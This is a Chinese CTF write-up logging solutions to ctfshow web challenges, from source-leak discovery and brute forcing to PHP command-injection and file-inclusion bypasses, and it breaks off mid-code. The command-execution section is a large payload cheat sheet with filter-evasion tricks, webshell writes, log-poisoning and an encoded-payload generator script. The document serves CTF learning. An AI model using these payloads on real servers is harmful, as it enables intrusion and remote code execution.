---
title: "ctfshow题目记录"
description: "ctfshow Web 题目记录：双写绕过、文件包含、SQL 注入、爆破与信息收集等题型的解题过程。"
pubDatetime: 2024-02-25T00:00:00+08:00
tags:
  - CTF
  - Web
  - ctfshow
draft: false
hideEditPost: true
---

主要包含ctfshow做题记录



## 双写绕过



![image-20240116183121220](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116183121220.png?imageMogr2/format/webp)

## 文件包含

![image-20240116183935852](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116183935852.png?imageMogr2/format/webp)

file_get_contents 可以传入数据流或者文件名或者协议

include传入文件名或者协议

```
abc=data://text/plain;base64,code




php://filter/convert.base64-encode/resource=flag.php
```



## vim

 增加.swp后缀



![image-20240116221456281](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116221456281.png?imageMogr2/format/webp)



## php5 intval





![image-20240117093643360](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240117093643360.png?imageMogr2/format/webp)

![image-20240117094321830](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240117094321830.png?imageMogr2/format/webp)



php5 中intval 存在问题，会将intval('2e5') 转换为2

![image-20240117094707459](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240117094707459.png?imageMogr2/format/webp)

## 信息收集

### web1



![image-20240123190339617](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123190339617.png?imageMogr2/format/webp)



### web2

![image-20240123190614638](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123190614638.png?imageMogr2/format/webp)

页面不允许右键。



### web3

![image-20240123190944710](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123190944710.png?imageMogr2/format/webp)

没开burp，响应报头。

### web4

![image-20240123191140428](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123191140428.png?imageMogr2/format/webp)

### web5

没见过，奇奇怪怪的phps文件

index.phps

![image-20240123192443773](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123192443773.png?imageMogr2/format/webp)

### web6

www.zip



![image-20240123194220129](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123194220129.png?imageMogr2/format/webp)



### web7

/.git/泄露



### web8

![image-20240123201014832](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123201014832.png?imageMogr2/format/webp)

/.svn/

泄露



![image-20240123201038399](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123201038399.png?imageMogr2/format/webp)

### web9

swp泄露



![image-20240123204511741](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123204511741.png?imageMogr2/format/webp)



### web10

cookie

![image-20240123205046592](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123205046592.png?imageMogr2/format/webp)



![](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240123213249836.png



### web11



不懂而且payload本地运行失败，先咕咕



nslookup -query=any flag.ctfshow.com



### web12

![image-20240124085707865](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124085707865.png?imageMogr2/format/webp)

电话为admin密码

![image-20240124085653399](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124085653399.png?imageMogr2/format/webp)

### web13

![image-20240124103430077](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124103430077.png?imageMogr2/format/webp)



document泄露

![image-20240124103444883](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124103444883.png?imageMogr2/format/webp)



![image-20240124103515826](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124103515826.png?imageMogr2/format/webp)

### web14



前台图片爆editor

![image-20240124104812569](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124104812569.png?imageMogr2/format/webp)



这里图片空间直接列全部目录感觉是改过配置，略微逆天，找到flag



![image-20240124104916816](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124104916816.png?imageMogr2/format/webp)



### web15

![image-20240124105354548](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124105354548.png?imageMogr2/format/webp)



前台qq邮箱加过去qq好友显示西安



![image-20240124105421545](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124105421545.png?imageMogr2/format/webp)

![image-20240124105433636](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124105433636.png?imageMogr2/format/webp)

### web16

字典里没有tz.php的php探测界面，已经添加了，

![image-20240124110629272](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124110629272.png?imageMogr2/format/webp)



![image-20240124110645508](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124110645508.png?imageMogr2/format/webp)

看的wp

### web17

![image-20240124111927418](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124111927418.png?imageMogr2/format/webp)

backup.sql

### web18

![image-20240124115620929](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124115620929.png?imageMogr2/format/webp)



![image-20240124115634367](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124115634367.png?imageMogr2/format/webp)



![image-20240124115644406](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124115644406.png?imageMogr2/format/webp)


### web19

![image-20240124120511538](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124120511538.png?imageMogr2/format/webp)



前端js分析，aes解密

![image-20240124120536154](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124120536154.png?imageMogr2/format/webp)

### web20

![image-20240124121025965](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124121025965.png?imageMogr2/format/webp)

/db/db.mdb



没扫出来。

## 爆破

### web21

basic认证爆破

notepad++

![image-20240124191521008](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124191521008.png?imageMogr2/format/webp)

![image-20240124191531841](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124191531841.png?imageMogr2/format/webp)



![image-20240124191756875](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124191756875.png?imageMogr2/format/webp)



或者用burp的base64



特别注意

特别注意

认证爆破的时候去掉url编码

![image-20240124195136527](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124195136527.png?imageMogr2/format/webp)



不然无法爆破成功



![image-20240124195200785](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240124195200785.png?imageMogr2/format/webp)

### web22

子域名爆破





### web23待补

md5爆破，像宽搜，后面补



### web24



![image-20240126204753881](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126204753881.png?imageMogr2/format/webp)



mt_srand(372619038);后生成的mt_rand()是固定的值

![image-20240126204829166](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126204829166.png?imageMogr2/format/webp)

### web25

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-03 13:56:57
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-03 15:47:33
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


error_reporting(0);
include("flag.php");
if(isset($_GET['r'])){
    $r = $_GET['r'];
    mt_srand(hexdec(substr(md5($flag), 0,8)));
    $rand = intval($r)-intval(mt_rand());
    if((!$rand)){
        if($_COOKIE['token']==(mt_rand()+mt_rand())){
            echo $flag;
        }
    }else{
        echo $rand;
    }
}else{
    highlight_file(__FILE__);
    echo system('cat /proc/version');
}
```

mt_srand()用于确定随机数种子，一旦我们知道种子，那么mt_rand()就知道了，mt_rand的生成机制是知道种子，并且随着调用次数改变



解题步骤/?r=0获得第一次生成的随机数，使用工具./php_mt_seed 622404645 跑种子



得到跑出的第二个种子正确答案，注意php版本

![image-20240126214520962](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126214520962.png?imageMogr2/format/webp)

接着写出token值





![image-20240126214549215](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126214549215.png?imageMogr2/format/webp)



### web26

![image-20240126220052157](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126220052157.png?imageMogr2/format/webp)



直接爆就行

### web27

xls信息收集爆破身份八位数出生日期



fuzzDicts-master\passwordDict\birth.txt github项目

![image-20240126223022157](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126223022157.png?imageMogr2/format/webp)





621022********5237





![image-20240126223100164](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126223100164.png?imageMogr2/format/webp)





![image-20240126223134637](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126223134637.png?imageMogr2/format/webp)



### web28

看的writeup，感觉有点脑洞了从1~99 clumster bomb /a/b/





![image-20240126224053098](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126224053098.png?imageMogr2/format/webp)

![image-20240126224108211](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240126224108211.png?imageMogr2/format/webp)



## 命令执行



linux读文件



```

cat file.txt
more file.txt
less file.txt
head file.txt
tail file.txt
grep "{" flag.php
awk '{print $1}' flag.php
sed '' 123
tac 123
rev 123
nl 123
base64 123
comm 123 123
cut -f 1,2,3 123
iconv -f GBK -t UTF-8 file.txt > newfile.txt
base32 123
strings 123
base58 123
```

fuzz字典总结





```
?c=var_dump(scandir("."));
${PATH:~A}${PWD:~A}$IFS????.???
c=$ffi = FFI::cdef("int system(char* command);");$ffi ->system("id > a.txt");exit();
uaf执行命令
c=var_export(glob('../../..'.'/etc/*'));exit();
c=$conn = mysqli_connect("127.0.0.1", "root", "root", "information_schema"); $sql = "select load_file('/flag36.txt') as a"; $row = mysqli_query($conn, $sql); while($result=mysqli_fetch_array($row)){ echo $result['a']; } exit();
?><?php     $a=new DirectoryIterator("glob:///*");foreach($a as $f){echo($f->__toString().' ');}exit(0);?>
c=include('/flag.txt');exit();
c=include('/flag.txt');die();
c=include('/flag.txt');ob_flush();
c=include('/flag.txt');ob_end_flush();
echo(implode('---',scandir("/")));  //print和echo无法打印数组，利用implode函数将数组转换成字符串再打印
print(implode('---',scandir("/")));
include("../../../flag.txt");
require("../../../flag.txt");
?c=readgzfile("/flag.txt");
?c=var_export(scandir("."));
?c=system("cat%20fla*.php");
?c=highlight_file(next(array_reverse(scandir("."))));
?c=highlight_file(next(array_reverse(scandir("../../"))));
?c=highlight_file("flag.php");
?c=include($_POST['w']);&w=php://filter/convert.base64-encode/resource=flag.php
?c=include "php://filter/convert.base64-encode/resource=flag.php"; // | ?>
?c=system("tac fl*g.php");
?c=system("cp fl*g.php a.txt "); 最后有空格
访问/a.txt
?c=print_r(scandir(dirname('FILE'))); //扫文件
?c=print_r(scandir("../../");
?c=system('echo -e " <?php \n error_reporting(0); \n  \$c= \$_GET[\'c\']; \n eval(\$c); " > a.php');
/a.php?c=system("tac flag.php");
?c=echo%20`tac%20fla*`;
?c=eval($_GET[1]);&1=system("ls%20/");
?c=show_source("flag.php")
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
?c=include%0a$_GET[1]?>&1=php://filter/convert.base64-encode/resource=flag.php
?c=file_put_contents("ink.php",%20%27<?php%20eval($_POST["cmd"]);%20?>%27);
?c=passthru("tac%20fla*");
?c=eval($_GET[1]);&1=passthru("tac%09fla*");


?c=$a=sys;$b=tem;$d=$a.$b;$d("tac fl*");

?c=show_source(next(array_reverse(scandir(pos(localeconv())))));


?c=eval($_GET[1]);&1=passthru("tac%09fla*");
?c=eval($_GET[1]);&1=passthru("tac\$IFS\$9fla*");
?c=passthru(%22tac$IFS$9fla*%22);

?c=show_source(scandir(getcwd())[2]);
?c=include$_GET[a]?%3E&a=../../../../var/log/nginx/access.log
ua头文件包含写shell User-Agent: <?php file_put_contents("ink.php", '<?php eval($_POST["cmd"]); ?>'); ?> //有时候不行，文件没读写权限
?c=include%0a$_GET[1]?>&1=data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==
?c=include$_GET[1]?>&1=data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==
?c=(%8f%97%8f%96%91%99%90^%ff%ff%ff%ff%ff%ff%ff)(); //异或
?c=?><?=`/???/???%20*`; //无字母
?c=data://text/plain,<?=system("tac fla*")?>

?c=eval(next(reset(get_defined_vars())));&1=;system("tac%20flag.php"); 

?c=show_source(next(array_reverse(scandir(pos(localeconv())))));

?c=echo highlight_file(next(array_reverse(scandir(pos(localeconv())))));

?c=eval(array_pop(next(get_defined_vars())));//需要POST传入参数为1=system('tac fl*');


?c=show_source(next(array_reverse(scandir(getcwd()))));

?c=%28%22%13%19%13%14%05%0D%22%7C%22%60%60%60%60%60%60%22%29%28%22%03%01%14%00%06%0C%01%07%00%10%08%10%22%7C%22%60%60%60+%60%60%60%60.%60%60%60%22%29;

?c=%28%22%13%19%13%14%05%0D%22%7C%22%60%60%60%60%60%60%22%29%28%22%03%01%14%00%06%0C%01%07%00%10%08%10%22%7C%22%60%60%60+%60%60%60%60.%60%60%60%22%29

?c=%28%22%13%19%13%14%05%0D%22%7C%22%60%60%60%60%60%60%22%29%28%22%17%08%0F%01%0D%09%22%7C%22%60%60%60%60%60%60%22%29;
?c=%28%22%13%19%13%14%05%0D%22%7C%22%60%60%60%60%60%60%22%29%28%22%17%08%0F%01%0D%09%22%7C%22%60%60%60%60%60%60%22%29

?c=(%8c%86%8c%8b%9a%92^%ff%ff%ff%ff%ff%ff)(%96%9b^%ff%ff);

?c=ls;


?c=ls||
?c=tac flag.php||

c=tac%20flag*%0a
?c=tac${IFS}fla*.php||
/?c=tac%09fla*.php||
?c=tac$IFS$9fla*.php||
?c=tac%09fla?.php||
?c=c\at%09fla?.php|| //要查看源代码奇奇怪怪，
< 或者<>替换空格 用>之后会卡bug不能使用<和<>奇奇怪怪

?c=c'at%09fla?.php||
?c=c''at%09fla?.php||
?c=c''at<fla?.php||
?c=c''at<>fla?.php||
ca\t<f%27%27lag.php||
```







```
GET：?c=include$_GET[1]?>&1=php://input

POST：<?php system('tac flag.php');?>

需要注意,因为POST没有按照key=value封装数据, 因此hackBar认为数据有问题, 不会发送数据, 可以使用Burp Suite发送数据

补充: php://input默认读取没有处理过的POST数据

GET: ?c=php://input

POST: <?php system('tac flag.php');?>

```



|

```
import re
import urllib
from urllib import parse
import requests

contents = []

for i in range(256):
    for j in range(256):
        hex_i = '{:02x}'.format(i)
        hex_j = '{:02x}'.format(j)
        preg = re.compile(r'[0-9]|[a-z]|\^|\+|~|\$|\[|]|\{|}|&|-', re.I)
        if preg.search(chr(int(hex_i, 16))) or preg.search(chr(int(hex_j, 16))):
            continue
        else:
            a = '%' + hex_i
            b = '%' + hex_j
            c = chr(int(a[1:], 16) | int(b[1:], 16))
            if 32 <= ord(c) <= 126:
                contents.append([c, a, b])


def make_payload(cmd):
    payload1 = ''
    payload2 = ''
    for i in cmd:
        for j in contents:
            if i == j[0]:
                payload1 += j[1]
                payload2 += j[2]
                break
    payload = '("' + payload1 + '"|"' + payload2 + '")'
    return payload


URL = input('url:')
payload = make_payload('system') + make_payload('cat flag.php')
response = requests.post(URL, data={'c': urllib.parse.unquote(payload)})
print(response.text)
```



### web29

```PHP
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:26:48
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag/i", $c)){
        eval($c);
    }
    
}else{
    highlight_file(__FILE__);
}
```



*绕过关键字

?c=system("cat%20fla*.php");



![image-20240127092228994](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240127092228994.png?imageMogr2/format/webp)



writeup姿势



```

?c=highlight_file(next(array_reverse(scandir("."))));

1、用egrep效果一样egrep=grep  -E
c=system("cat fl*g.php | grep  -E 'fl.g' ");
2、此种方式需要右键源代码
c=system("cat fl*g.php");
3、
c=system("tac fl*g.php");
4、倒序输出文本
c=system("tac fl*g.php");
5、
c=system("cp fl*g.php a.txt ");
访问/a.txt
6、直接输出一个php这样就可以直接利用代码了,注意也是右键查看源代码
c=system('echo -e " <?php \n error_reporting(0); \n  \$c= \$_GET[\'c\']; \n eval(\$c); " > a.php');
/a.php?c=system("tac flag.php");

1、直接执行系统命令
?c=system("tac%20fla*"); 利用tac与system结合，拿到flag

因为可以利用system来间接执行系统命令，如果flag不在当前目录，也可以利用?c=system("ls"); 来查看到底在哪里。

2、内敛执行 （反字节符）
?c=echo%20`tac%20fla*`;
注意结尾的分号，注意写writeup时，因为有反字节符，要核对一下是否转义，需要再在页面上确认一下。 利用echo命令和tac相结合来实现。注意flag采用*绕过，`反字节符，是键盘左上角与~在一起的那个。

3、利用参数输入+eval
?c=eval($_GET[1]);&1=phpinfo();
试一下，没问题，可以看到phpinfo的信息。 然后就使用?c=eval($_GET[1]);&1=system(ls);看一下当前目录都有什么，也可以?c=eval($_GET[1]);&1=system("ls%20/");看一下根目录都有什么。 注意上一行结尾的分号都不能省略。因为是以php代码形式来执行的，所以结尾必须有分号。此外查看根目录时，必须用引号包裹，不太清楚原因，目前觉得因为system的参数必须是string。

4、利用参数输入+include
这里的eval也可以换为include，并且可以不用括号。但是仅仅可以用来读文件了。
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
（参考y4tacker师傅的解法：https://blog.csdn.net/solitudi/article/details/109837640）

也可以尝试写入木马 file_put_contents("alb34t.php",%20%27<?php%20eval($_POST["cmd"]);%20?>%27); 访问alb34t.php，然后就可以连马。

5、利用cp命令将flag拷贝到别处
?c=system("cp%20fl*g.php%20a.txt%20");
然后浏览器访问a.txt，读取即可。

```



### web30

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:42:26
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php/i", $c)){
        eval($c);
    }
    
}else{
    highlight_file(__FILE__);
}
```

?c=echo%20`cat%20fla*`;

反引号 + * 绕过

```
解法1：passthru
?c=passthru("tac%20fla*");

解法2：绕过*号
假如*号被过滤了，我们可以通过?c=passthru("ls");先获取flag.php是目标，然后再通过？来匹配单个字母，也就是fla?????匹配flag.php，试一下，成功。 ?c=passthru("tac%20fla?????");

解法3：反字节符配合echo
?c=echo(`ls`);

解法4：带参数输入
?c=eval($_GET[1]);&1=phpinfo();

?c=eval($_GET[1]);&1=system("tac%20flag.php");

拼接法 ?c=$a=sys;$b=tem;$d=$a.$b;$d("tac fl*");
```



### web31



```php

<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:49:10
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'/i", $c)){
        eval($c);
    }
    
}else{
    highlight_file(__FILE__);
}

```



```

c=eval($_GET[a]);&a=system('cat flag.php');

c=show_source(next(array_reverse(scandir(pos(localeconv())))));

过滤了空格，可以使用%09替代；也可以使用{$IFS}

?c=passthru("tac%09fla*");

01 使用eval嵌套。具体参数：passthru 结合%09
其中%09绕过空格 ?c=eval($_GET[1]);&1=passthru("tac%09fla*"); 这里需要注意括号的闭合，&的连接。

02 使用参数：passthru结合 $IFS$9
其中$IFS$9绕过空格，注意转义$符号 ?c=eval($_GET[1]);&1=passthru("tac\$IFS\$9fla*");

03 使用未被过滤的命令。passthru直接读取
?c=passthru(%22tac$IFS$9fla*%22); 也就是passthru("tac\$IFS\$9fla*");

04 使用pos(localeconv)来获取小数点
localeconv可以返回包括小数点在内的一个数组；pos去取出数组中当前第一个元素，也就是小数点。 scandir可以结合它扫描当前目录内容。 ?c=print_r(scandir(pos(localeconv()))); 可以看到当前目录下有flag.php 通过array_reverse把数组逆序，通过next取到第二个数组元素，也即flag.php 然后?c=show_source(next(array_reverse(scandir(pos(localeconv())))));

?c=passthru("tac%09fla*");



?c=show_source(scandir(getcwd())[2]);


```



### web32



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:56:31
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'|\`|echo|\;|\(/i", $c)){
        eval($c);
    }
    
}else{
    highlight_file(__FILE__);
}
```



这里禁用了; ，参考writeup

```

参照sdellone的wp，进行了改进和解释

c=include%0a$_GET[1]?>&1=php://filter/convert.base64-encode/resource=flag.php #这是sdellone的payload
c=include$_GET[1]?>&1=php://filter/convert.base64-encode/resource=flag.php #这是我的payload
其实两者的差距只在于一个%0a，改不改无所谓，下面解释各成分作用

首先是include+参数1，作用是包含参数1的文件，运用了文件包含漏洞，最后的文件名字可以改为/etc/passwd和nginx的日志文件来定位flag位置
然后是%0a作用，这是url回车符，因为空格被过滤。事实上，删去也无所谓，似乎php会自动给字符串和变量间添加空格（经检验，只在eval中有效，echo中无效，还是得要空格）
后面的?>的作用是作为绕过分号，作为语句的结束。原理是：php遇到定界符关闭标签会自动在末尾加上一个分号。简单来说，就是php文件中最后一句在?>前可以不写分号。
在c中引用了参数1，然后&后对参数1定义，运用文件包含漏洞
```



```
?c=include$_GET[1]?>&1=data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==

```

### web33

```
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
```



### web34

```
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php

```

### web35

```
?c=include$_GET[1]?>&1=php://filter/read=convert.base64-encode/resource=flag.php
```

### web36

```
?c=include$_GET[a]?>&a=php://filter/read=convert.base64-encode/resource=flag.php
```



### web37

```
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZmxhZy5waHAnKTs=
```



### web38



```
?c=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgZmxhZy5waHAnKTs=
```



### web39

include增加.php后缀

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 06:13:21
# @email: h1xa@ctfer.com
# @link: https://ctfer.com
*/

//flag in flag.php
error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag/i", $c)){
        include($c.".php");
    }
        
}else{
    highlight_file(__FILE__);
}
```

```
?c=data://text/plain,<?=system("tac%20fla*")?>

?c=data://text/plain,<?=system("tac%20fla*")?> //

拼接的php可以不用管,include只会处理<?php ?>内部的内容，对flag的过滤可以采用拼接的方式

```



### web40

看看符号是不是中文，这里的()就是中文



```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 06:03:36
# @email: h1xa@ctfer.com
# @link: https://ctfer.com
*/


if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/[0-9]|\~|\`|\@|\#|\\$|\%|\^|\&|\*|\（|\）|\-|\=|\+|\{|\[|\]|\}|\:|\'|\"|\,|\<|\.|\>|\/|\?|\\\\/i", $c)){
        eval($c);
    }
        
}else{
    highlight_file(__FILE__);
}
```



```
?c=highlight_file(next(array_reverse(scandir(dir))));
?c=show_source(next(array_reverse(scandir(pos(localeconv())))));

```

### web41 |



看不懂 看看payload利用的是或运算

现在异或 取反 |运算都有了，差个&运算



```
c=%28%22%13%19%13%14%05%0D%22%7C%22%60%60%60%60%60%60%22%29%28%22%17%08%0F%01%0D%09%22%7C%22%60%60%60%60%60%60%22%29
```

```
import re
import urllib
from urllib import parse
import requests

contents = []

for i in range(256):
    for j in range(256):
        hex_i = '{:02x}'.format(i)
        hex_j = '{:02x}'.format(j)
        preg = re.compile(r'[0-9]|[a-z]|\^|\+|~|\$|\[|]|\{|}|&|-', re.I)
        if preg.search(chr(int(hex_i, 16))) or preg.search(chr(int(hex_j, 16))):
            continue
        else:
            a = '%' + hex_i
            b = '%' + hex_j
            c = chr(int(a[1:], 16) | int(b[1:], 16))
            if 32 <= ord(c) <= 126:
                contents.append([c, a, b])


def make_payload(cmd):
    payload1 = ''
    payload2 = ''
    for i in cmd:
        for j in contents:
            if i == j[0]:
                payload1 += j[1]
                payload2 += j[2]
                break
    payload = '("' + payload1 + '"|"' + payload2 + '")'
    return payload


URL = input('url:')
payload = make_payload('system') + make_payload('cat flag.php')
response = requests.post(URL, data={'c': urllib.parse.unquote(payload)})
print(response.text)
```



### web42

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 20:51:55
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    system($c." >/dev/null 2>&1");
}else{
    highlight_file(__FILE__);
}
```

```
?c=ls;
```

### web43



参考wp



```
?c=ls||
?c=tac flag.php||

c=tac%20flag*%0a

```



### web44

```
?c=tac%20fla*.php||

```



### web45

绕空格

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:35:34
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| /i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```



```
?c=tac${IFS}fla*.php||
/?c=tac%09fla*.php||
?c=tac$IFS$9fla*.php||
```

### web46

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 21:50:19
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```



```
?c=tac%09fla?.php||
?c=c\at%09fla?.php|| //要查看源代码奇奇怪怪，
<替换空格一直不知道为什么一直不行
```

### web47



```
?c=tac%09fla?.php||
?c=c\at%09fla?.php|| //要查看源代码奇奇怪怪，
<替换空格一直不知道为什么一直不行
```



### web48

```
?c=tac%09fla?.php||
?c=c\at%09fla?.php|| //要查看源代码奇奇怪怪，
<替换空格一直不知道为什么一直不行
?c=c'at%09fla?.php||
?c=c''at%09fla?.php||
?c=c''at<fla?.php||
?c=c''at<>fla?.php||

```



### web49

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:22:43
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`|\%/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```



```
http://8c834893-9df5-43dc-bcc0-6cf1fd600e45.challenge.ctf.show/?c=tac%3Cfla\g.php||

<空格绕过
```



### web50



```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:32:47
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`|\%|\x09|\x26/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```



```
http://d36479c5-8fc9-4fad-97a8-aa37b0d42180.challenge.ctf.show/?c=tac%3Cfla\g.php||
```

### web51





```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-05 22:42:52
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|tac|awk|strings|od|curl|\`|\%|\x09|\x26/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

```
?c=t\ac<fla\g.php||
```

\绕

’绕的话用burp传参浏览器可能会自动urlencode

### web52

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
